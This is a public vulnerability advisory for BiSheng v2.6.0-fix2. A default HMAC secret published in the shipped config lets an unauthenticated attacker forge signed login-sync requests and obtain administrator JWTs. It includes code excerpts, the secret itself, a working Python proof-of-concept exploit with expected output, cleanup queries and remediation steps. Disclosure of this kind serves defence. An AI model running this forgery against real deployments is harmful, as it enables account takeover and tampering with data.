# BiSheng v2.6.0-fix2 hard-coded gateway HMAC secret allows login-sync JWT forgery (CWE-798, CVSS 9.1)

## Summary

BiSheng v2.6.0-fix2 ships a default HMAC secret in its deployment configuration, and the same value is published in the open-source repository. An unauthenticated network attacker who knows that value can sign a POST to /api/v1/internal/sso/login-sync and receive a valid HS256 JWT for any active account whose external_user_id is known and that passes the service's normal login-access guard (a role with an effective menu, or a department or group administrator), including the initial administrator (user 1) when that account is reachable, and the token is then accepted as the access_token_cookie for normal authenticated API calls. The login account is the external_id (person ID), a known or guessable identifier: admin-created users default external_id to their user name, and in our 2026-11-19 run the administrator's external_id was bisheng-admin. No account, cookie, API key, LLM, or embedding model is required; the only preconditions are a reachable backend and knowledge of one existing external_user_id whose account passes that guard.

## Details

Affected product: BiSheng (dataelement/bisheng)
Affected version: v2.6.0-fix2 (verified; earlier 2.x versions were not dynamically tested)
Component: SSO sync Gateway callbacks, specifically POST /api/v1/internal/sso/login-sync and the HMAC verification dependency that guards it
CWE: CWE-798 (primary), CWE-321

ROOT CAUSE

The deployment configuration shipped with the project contains a fixed HMAC secret:

    docker/bisheng/config/config.yaml:34-36
      sso_sync:
        gateway_hmac_secret: "bisheng-local-hmac-20260422"
        signature_header: "X-Signature"

The same constant is repeated in the shipped compose file, and that config file is mounted into the backend container:

    docker/docker-compose.yml:89
          BS_SSO_SYNC__GATEWAY_HMAC_SECRET: "bisheng-local-hmac-20260422"

    docker/docker-compose.yml:102
          - ${DOCKER_VOLUME_DIRECTORY:-.}/bisheng/config/config.yaml:/app/bisheng/config.yaml

The code-side default is an empty string and fails closed, which shows that the shipped value is meant to be replaced per deployment:

    src/backend/bisheng/core/config/sso_sync.py:13-21
        gateway_hmac_secret: str = Field(
            default='',
            description=(
                'Shared secret for HMAC-SHA256 signing between the Gateway and '
                'bisheng. Empty value blocks all traffic on the two SSO sync '
                'endpoints (fail-closed). Override via env '
                'BS_SSO_SYNC__GATEWAY_HMAC_SECRET.'
            ),
        )

The verification dependency uses the effective secret as the HMAC-SHA256 key over METHOD, PATH, and the raw body:

    src/backend/bisheng/sso_sync/domain/services/hmac_auth.py:44-55
    def compute_signature(
        method: str, path: str, raw_body: bytes, secret: str,
    ) -> str:
        """Compute the canonical HMAC-SHA256 hex digest for F014 Gateway calls.

        Exposed separately so tests + Gateway-side tooling can share the exact
        same signing function.
        """
        msg = f'{method.upper()}\n{path}\n'.encode() + (raw_body or b'')
        return hmac.new(
            secret.encode('utf-8'), msg, hashlib.sha256,
        ).hexdigest()

    src/backend/bisheng/sso_sync/domain/services/hmac_auth.py:66-72
        secret = settings.sso_sync.gateway_hmac_secret
        if not secret:
            logger.error(
                'F014 HMAC verification failed: sso_sync.gateway_hmac_secret '
                'is not configured; rejecting request (fail-closed).'
            )
            raise SsoHmacInvalidError.http_exception('hmac secret not configured')

The endpoint is mounted unconditionally and is exempt from the normal JWT and tenant checks; its only authentication gate is verify_hmac:

    src/backend/bisheng/sso_sync/api/endpoints/login_sync.py:24-33
    @router.post(
        '/internal/sso/login-sync',
        response_model=UnifiedResponseModel[LoginSyncResponse],
        summary='Gateway SSO login sync (HMAC-signed)',
    )
    async def login_sync(
        payload: LoginSyncRequest,
        request: Request,
        _: None = Depends(verify_hmac),
    ):

    src/backend/bisheng/api/router.py:85
    router.include_router(sso_sync_router)

    src/backend/bisheng/utils/http_middleware.py:30-32
        "/api/v1/internal/sso/login-sync",
        "/api/v1/internal/sso/gateway-wecom-org-sync",
        "/api/v1/departments/sync",

On success the service upserts the user identified by external_user_id and returns a freshly signed JWT:

    src/backend/bisheng/sso_sync/domain/services/login_sync_service.py:149-153
                user, full_department_override = await cls._upsert_user(
                    payload,
                    request_ip=request_ip,
                    row_source=row_source,
                )

    src/backend/bisheng/sso_sync/domain/services/login_sync_service.py:228-243
                auth_jwt = AuthJwt()
                token_version = await UserDao.aget_token_version(user.user_id)
                access_token = LoginUser.create_access_token(
                    user,
                    auth_jwt,
                    tenant_id=leaf_tenant.id,
                    token_version=token_version,
                )
            finally:
                current_tenant_id.reset(token)

        return LoginSyncResponse(
            user_id=user.user_id,
            leaf_tenant_id=leaf_tenant.id,
            token=access_token,
        )

The lookup also adopts an existing row that was created under a different source, because the fallback is a plain external_id lookup and the row's source is then rewritten:

    src/backend/bisheng/sso_sync/domain/services/login_sync_service.py:259-281
        user = await UserDao.aget_by_source_external_id(row_source, ext)
        if user is None:
            legacy = await UserDao.aget_by_external_id(ext)
            if legacy is not None:
                if int(getattr(legacy, "delete", 0) or 0) == 1:
                    # Do not re-adopt disabled rows unless the sync payload
                    # explicitly states account state (e.g. WeCom enable/disable).
                    if payload.account_disabled is None:
                        raise UserForbiddenError.http_exception()
                old_source = legacy.source
                write_migration_audit = False
                if old_source == row_source:
                    # Race: another writer flipped the row between our two
                    # lookups. Adopt it as-is, no migration audit needed.
                    user = legacy
                else:
                    legacy.source = row_source
                    write_migration_audit = True
                    full_department_override = old_source == "local"
                    user = legacy
                cls._apply_user_attrs(user, attrs)
                cls._touch_user_sync_time(user)
                await UserDao.aupdate_user(user)

The same request can write department-admin authorization tuples:

    src/backend/bisheng/sso_sync/domain/services/login_sync_service.py:176-180
                await cls._sync_department_admin_tuples(
                    user.user_id,
                    payload.department_admin_external_ids,
                    row_source=row_source,
                )

    src/backend/bisheng/sso_sync/domain/services/login_sync_service.py:675
                ops.extend(DepartmentChangeHandler.on_admin_set(did, [user_id]))

WHY THIS IS A VULNERABILITY

We tested and rejected the following alternative explanations:

- "The default is meant to be rotated at deploy time, so this is operator error." We verified at runtime that the effective secret equals the shipped value, and that setting BS_SSO_SYNC__GATEWAY_HMAC_SECRET to a different value does not change it: the effective source is the mounted config.yaml, and the environment override advertised in the field description has no effect in this build. An operator who believes the secret was rotated is therefore still using the published value. A shipped default that silently wins over the documented override is the vulnerability, not a deployment mistake.
- "The Gateway callbacks are internal-only." The shipped compose publishes the backend on 7860:7860 and the frontend on 3001:3001, and nginx proxies /api to backend:7860. The compose file configures no network allowlist, API key, or client certificate on these routes. The endpoint is deliberately placed in the JWT and tenant-check exemption list (utils/http_middleware.py:30-32), so verify_hmac is the only authentication gate, and the design assumption in the endpoint docstring is not a security control.
- "The HMAC cannot be forged without the real key." We forged it with the published value. The signed request returned a 259-character HS256 JWT for user_id=1, and GET /api/v1/user/info with that token as access_token_cookie returned status 200 with user_id 1 and role admin. Four negative controls (missing header, wrong secret, tampered body, substituted path) were all rejected with business code 19301, which proves the signature check itself works and that the only weakness is key secrecy.
- "The attacker still needs a valid external_user_id." The login account is the external_id (person ID), a known or guessable identifier. Self-registration (src/backend/bisheng/user/domain/services/user.py:248-261) requires a caller-supplied non-empty external_id ("Person ID is required") and stores it as the account's person ID; the first registrant becomes user_id=1 with the administrator role (same file, 282-287). Admin-created users default external_id to user_name (user.py:181-193). Accounts created from the settings.admin bootstrap block have a NULL external_id and cannot be adopted. We state those limitations honestly rather than claiming every account is reachable: the endpoint also enforces the normal login-access guard (user.py:375-417) and rejects disabled rows unless the payload explicitly sets account_disabled (login_sync_service.py:262-267). An attacker who needs to satisfy the guard can do so with the same published key: create a department through /api/v1/departments/sync, then send login-sync with that department as the primary department and also listed in department_admin_external_ids; the department-admin tuple is written (login_sync_service.py:176-180, 675) before the access guard runs (login_sync_service.py:217).
- "The login-sync feature is behind the gateway_login switch." gateway_login is not read anywhere in the Python backend; the router is always mounted (src/backend/bisheng/api/router.py:85), and the HMAC dependency is the only route-level authentication dependency on the endpoint (the service-level login-access guard at login_sync_service.py:217 runs later, at token issuance). Disabling the commercial-gateway switch does not disable these routes.
- "This is a trust-boundary design choice, not a vulnerability." A shared-key trust boundary is only as strong as the confidentiality of the key. Publishing a working default key in the repository hands every reader the ability to cross that boundary; that is the definition of CWE-798, and the correct design is a per-deployment random secret that the product refuses to start without.

## Proof of Concept

Preconditions:
  - A network-reachable BiSheng v2.6.0-fix2 backend. The shipped compose publishes the backend on 7860:7860 (docker/docker-compose.yml:86) and the frontend on 3001:3001 (:161).
  - Pin the backend image to v2.6.0-fix2. The shipped compose default tag is v2.6.0-fix (docker/docker-compose.yml:84), so override it before reproducing.
  - BISHENG_EXTERNAL_ID must be the external_user_id of an existing active account that passes the service's normal login-access guard (a role with an effective menu, or a department or group administrator). The external_id is the account's person ID: self-registration requires a caller-supplied person ID, and admin-created users default it to their user name. The first registrant becomes user_id=1 with the administrator role, which passes the guard. The settings.admin bootstrap account has a NULL external_id and cannot be adopted. In our 2026-11-19 run the administrator's external_id was bisheng-admin.
  - No account, cookie, or Authorization header is needed to call login-sync. The only credential used below is the JWT that the service itself returns.
  - No LLM or embedding model is required.
  - The call writes sync state on the target account: user.source, user.update_time, one auditlog row, one org_sync_log row, and membership rows may change. Run this only on a disposable instance and restore the state afterwards (see Cleanup).

Setup:
    export BISHENG_BASE=http://127.0.0.1:7860
    export BISHENG_EXTERNAL_ID=bisheng-admin
    (Windows: use set VAR=value in cmd, or $env:VAR="value" in PowerShell. Both variables have defaults in the script, so they can be omitted locally.)

Save the following as poc_bisheng_hmac_login_sync.py, then run:
    python3 poc_bisheng_hmac_login_sync.py

Script:

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC — BiSheng v2.6.0-fix2 hard-coded gateway HMAC secret allows login-sync JWT forgery (CWE-798, CVSS 9.1)
# Dynamically verified 2026-11-19 against BiSheng v2.6.0-fix2.

import hashlib
import hmac
import json
import os
import secrets
import time
import urllib.error
import urllib.request

BASE = os.environ.get("BISHENG_BASE", "http://127.0.0.1:7860").rstrip("/")
EXTERNAL_ID = os.environ.get("BISHENG_EXTERNAL_ID", "bisheng-admin")
# Shipped default from docker/bisheng/config/config.yaml:35. This is a public
# default value, not a real credential.
DEFAULT_SECRET = "bisheng-local-hmac-20260422"
LOGIN_SYNC = "/api/v1/internal/sso/login-sync"
MARKER = "BISHENG_MARKER_" + secrets.token_hex(4)

def sign(method, path, raw_body, secret):
    message = (method.upper() + "\n" + path + "\n").encode() + raw_body
    return hmac.new(secret.encode("utf-8"), message, hashlib.sha256).hexdigest()

def send(method, path, body=None, headers=None):
    request = urllib.request.Request(BASE + path, data=body, method=method)
    if body is not None:
        request.add_header("Content-Type", "application/json")
    for key, value in (headers or {}).items():
        request.add_header(key, value)
    try:
        with urllib.request.urlopen(request, timeout=30) as response:
            return response.status, response.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read()
    except urllib.error.URLError as exc:
        return -1, repr(exc).encode()

def body_code(raw):
    try:
        return json.loads(raw.decode("utf-8", "replace")).get("status_code")
    except Exception:
        return None

def show(label, status, raw):
    print("[*] %s: HTTP %s body_status_code %s" % (label, status, body_code(raw)))
    print("    " + raw.decode("utf-8", "replace")[:300].replace("\n", " "))

now = int(time.time())
payload = json.dumps(
    {"external_user_id": EXTERNAL_ID, "ts": now},
    separators=(",", ":"),
).encode()
tampered = json.dumps(
    {"external_user_id": EXTERNAL_ID, "ts": now + 3600},
    separators=(",", ":"),
).encode()
print("[*] run marker:", MARKER)

# Case A: no signature header
status, raw = send("POST", LOGIN_SYNC, payload)
show("A no signature", status, raw)

# Case B: signature with a wrong secret
signature = sign("POST", LOGIN_SYNC, payload, "wrong-secret")
status, raw = send("POST", LOGIN_SYNC, payload, {"X-Signature": signature})
show("B wrong secret", status, raw)

# Case C: signature with the shipped default secret
signature = sign("POST", LOGIN_SYNC, payload, DEFAULT_SECRET)
status, raw = send("POST", LOGIN_SYNC, payload, {"X-Signature": signature})
show("C default secret forge", status, raw)
data = {}
try:
    data = json.loads(raw.decode("utf-8", "replace")).get("data") or {}
except Exception:
    pass
token = data.get("token")
print("    user_id:", data.get("user_id"), "token_length:", len(token or ""))

# Case C follow-up: use the forged token as the normal access cookie
if token:
    status, raw = send(
        "GET", "/api/v1/user/info",
        headers={"Cookie": "access_token_cookie=" + token},
    )
    show("C forged JWT /user/info", status, raw)

# Case D: sign one body, send another
signature = sign("POST", LOGIN_SYNC, payload, DEFAULT_SECRET)
status, raw = send("POST", LOGIN_SYNC, tampered, {"X-Signature": signature})
show("D tampered body", status, raw)

# Case E: sign a different path
signature = sign("POST", "/api/v1/departments/sync", payload, DEFAULT_SECRET)
status, raw = send("POST", LOGIN_SYNC, payload, {"X-Signature": signature})
show("E substituted path", status, raw)

print("[*] The login-sync call writes sync state. Cleanup templates:")
print("    SELECT id, action, operator_id, target_type, target_id, create_time FROM bisheng.auditlog WHERE action='user.source_migrated' AND operator_id=0 ORDER BY create_time DESC;")
print("    SELECT id, trigger_type, create_time FROM bisheng.org_sync_log WHERE trigger_type='sso_realtime' ORDER BY create_time DESC;")
print("    Restore bisheng.user.source, update_time, token_version, delete to the pre-test values; delete the bisheng.auditlog and bisheng.org_sync_log rows created by this run; restore the bisheng.user_department rows.")
```

Expected result:
  - A returns HTTP 200 with body status_code 19301 and status_message "missing signature header".
  - B returns HTTP 200 with body status_code 19301 and status_message "invalid signature".
  - C returns HTTP 200 with body status_code 200, data.user_id 1, and a 259-character HS256 JWT; the follow-up GET /api/v1/user/info returns HTTP 200 with body status_code 200, user_id 1, and role admin.
  - D returns HTTP 200 with body status_code 19301 ("invalid signature"), proving the raw body is covered by the signature.
  - E returns HTTP 200 with body status_code 19301 ("invalid signature"), proving the path is covered by the signature.
  - The HTTP 200 wrapper on the negative controls is the framework error envelope; body status_code 19301 is the real rejection.
  - In our 2026-11-19 run the login-sync call changed user.source from local to wecom (the default sync source), changed user.update_time to 2026-11-19 10:12:02, added one auditlog row (action user.source_migrated, operator_id 0), added one org_sync_log row (trigger_type sso_realtime), and rebuilt the user_department row (id 2 to id 5). No user, department, or tenant rows were created.
  - Cleanup restored user.source to local, user.update_time to 2026-11-18 17:09:31, token_version to 1, and delete to 0; the new auditlog and org_sync_log rows were deleted and the user_department rows were restored. The forged token is held in memory only and is never written to disk.

## Impact

Vulnerability class: use of a hard-coded cryptographic credential (CWE-798 / CWE-321) that authenticates a trust boundary between the Gateway and the application.

Who is affected: default deployments that use the shipped docker/bisheng/config/config.yaml and the shipped compose file. That file is mounted into the backend container, and the same constant is repeated in the compose environment; the secret is therefore public for every deployment that did not change that file. The code-side default is empty and fail-closed, so the exposure comes specifically from the shipped configuration, which is the default path.

Attacker capabilities:
  - Forge any request protected by this HMAC key, including /api/v1/internal/sso/login-sync, /api/v1/internal/sso/gateway-wecom-org-sync, /api/v1/departments/sync, and the two department relink endpoints.
  - Obtain a valid JWT for any active account whose external_user_id is known and that passes the service's normal login-access guard (a role with an effective menu, or a department or group administrator), without authentication; if the account is the initial administrator (user 1), this is full administrative access.
  - Read and act with that user's permissions, because the returned token is accepted as the normal access_token_cookie.
  - Write department-admin authorization tuples through department_admin_external_ids, and adopt an existing local account, rewriting its source.
  - Upsert and archive departments through the same signed surface.

CVSS 3.1: 9.1 (Critical) - CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N
  AV:N  the backend is published on 7860:7860 in the shipped compose file
  AC:L  the secret is published and the endpoint is open; no special conditions beyond knowing one external_user_id
  PR:N  no account or credential is required; the HMAC key is public
  UI:N  no other user interaction is required
  S:U   the application and the tenant data it exposes are in the same deployment security scope
  C:H   the forged JWT exposes the impersonated user's data, including administrative data when user 1 is targeted
  I:H   the same request writes user state, memberships, department-admin tuples, and department records
  A:N   this path does not stop the service; it is not a denial of service

Alternative scoring:
  - If department archival is treated as an availability impact, A:L gives CVSS 3.1 9.4 (Critical) (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:L).
  - If the Gateway is treated as a separate security scope from the application, S:C gives CVSS 3.1 10.0 (Critical) (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:N).
  - If a target-specific external_user_id is treated as a secret, AC:H gives CVSS 3.1 7.4 (High) (CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:N); the external_id is a known or guessable person ID (admin-created users default it to their user name), which makes AC:L the primary.

## Affected products

| Field | Value |
|------|------|
| **Vendor** | `dataelement` |
| **Product** | `BiSheng` (`dataelement/bisheng`) |
| **Affected versions** | `2.6.0-fix2` (verified; commit `09b9b4d8`, GitHub Release 2026-08-11). Earlier 2.x versions were not dynamically tested. |
| **Patched versions** | None on the 2.6.x line. The fix first shipped in v3.0.0 (source-verified, not dynamically tested): `docker/bisheng/config/config.yaml:55` uses `!env ${BISHENG_GATEWAY_HMAC_SECRET}` and the compose passes `${BISHENG_GATEWAY_HMAC_SECRET:-}`; the published literal is removed. |

The current default-branch `SECURITY.md` (September 2026) lists 3.0.x as the current release line and states that 2.6.x receives critical fixes only. The v2.6.0-fix2 tag itself ships a November 2024 `SECURITY.md` (14 business days, a 90-day window, and an "All other versions" unsupported table); the current default-branch policy is the one displayed on the project's private report form and is the policy this report is filed under.

## Severity

| Field | Value |
|------|------|
| **Severity** | `Critical` |
| **Vector string** | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N` |
| **Score** | `9.1` |

Computed with the official FIRST CVSS v3.1 formula: ISS = 1-(1-0.56)(1-0.56)(1-0.00) = 0.806400; Impact (S:U) = 6.42 x 0.806400 = 5.177088; Exploitability = 8.22 x 0.85 x 0.77 x 0.85 x 0.85 = 3.887043; Base = roundup(5.177088 + 3.887043) = 9.1.

## Remediation

1. Do not ship a working default HMAC secret. Generate a per-deployment random secret, or require explicit configuration and refuse to start when the value is empty or equal to a published placeholder.
2. Remove the dead BS_SSO_SYNC__GATEWAY_HMAC_SECRET environment variable or fix the settings loader so that an environment override actually takes effect; otherwise operators cannot rotate the key as documented.
3. Rotate the secret on existing deployments, and invalidate tokens issued through login-sync (for example by advancing the user token_version or rotating the JWT signing key) because forged JWTs remain valid until expiry.
4. Restrict the internal SSO and department-sync routes to the gateway's network identity (mutual TLS or an allowlist) instead of relying on a shared string alone.
5. Log and alert on login-sync calls that arrive from outside the gateway address range, and rate-limit the endpoint.

## Weaknesses

| # | CWE | Name | Rationale |
|:--:|------|------|-----------|
| 1 (primary) | CWE-798 | Use of Hard-coded Credentials | Primary weakness: the root cause described in Details. |
| 2 | CWE-321 | Use of Hard-coded Cryptographic Key | Secondary classification supported by the same chain. |

## Timeline

| Date | Event |
|------|-------|
| 2026-11-19 | Dynamically verified against v2.6.0-fix2 |
| 2026-11-23 | Reported privately to the vendor (GitHub Security Advisory GHSA-w22g-22hv-m63m) |
| 2026-12-08 | This advisory published (vendor's 10-business-day response window expired 2026-12-07 with no response) |
| 2026-12-10 | Reported to the vendor (public GitHub issue [#2939](https://github.com/dataelement/bisheng/issues/2939)) |

## Credit

Discovered and documented by Yongbo Yu ([ybyu-ieu](https://github.com/ybyu-ieu)).
